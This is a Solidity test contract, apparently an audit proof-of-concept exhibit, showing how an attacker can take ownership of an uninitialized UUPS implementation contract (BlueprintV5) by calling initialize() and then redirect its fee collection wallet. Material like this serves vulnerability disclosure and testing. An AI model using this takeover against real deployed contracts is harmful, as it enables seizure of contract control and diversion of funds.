// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L13b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // In a real UUPS deployment the implementation contract is deployed
        // and left uninitialized (only the proxy is initialized).
        BlueprintV5 impl = new BlueprintV5();

        address attacker = address(0xA11CE);
        vm.prank(attacker);
        bool ok = _bypass(
            "initializeUninitializedImplementation",
            address(impl),
            abi.encodeWithSignature("initialize()")
        );
        assertTrue(ok, "initialize on uninitialized implementation failed");
        assertEq(impl.owner(), attacker, "attacker did not gain ownership of implementation");

        // Attacker now controls owner-only functions on the implementation.
        vm.prank(attacker);
        impl.setFeeCollectionWalletAddress(address(0xBEEF));
        assertEq(impl.feeCollectionWalletAddress(), address(0xBEEF), "attacker could not set fee wallet");
    }
}
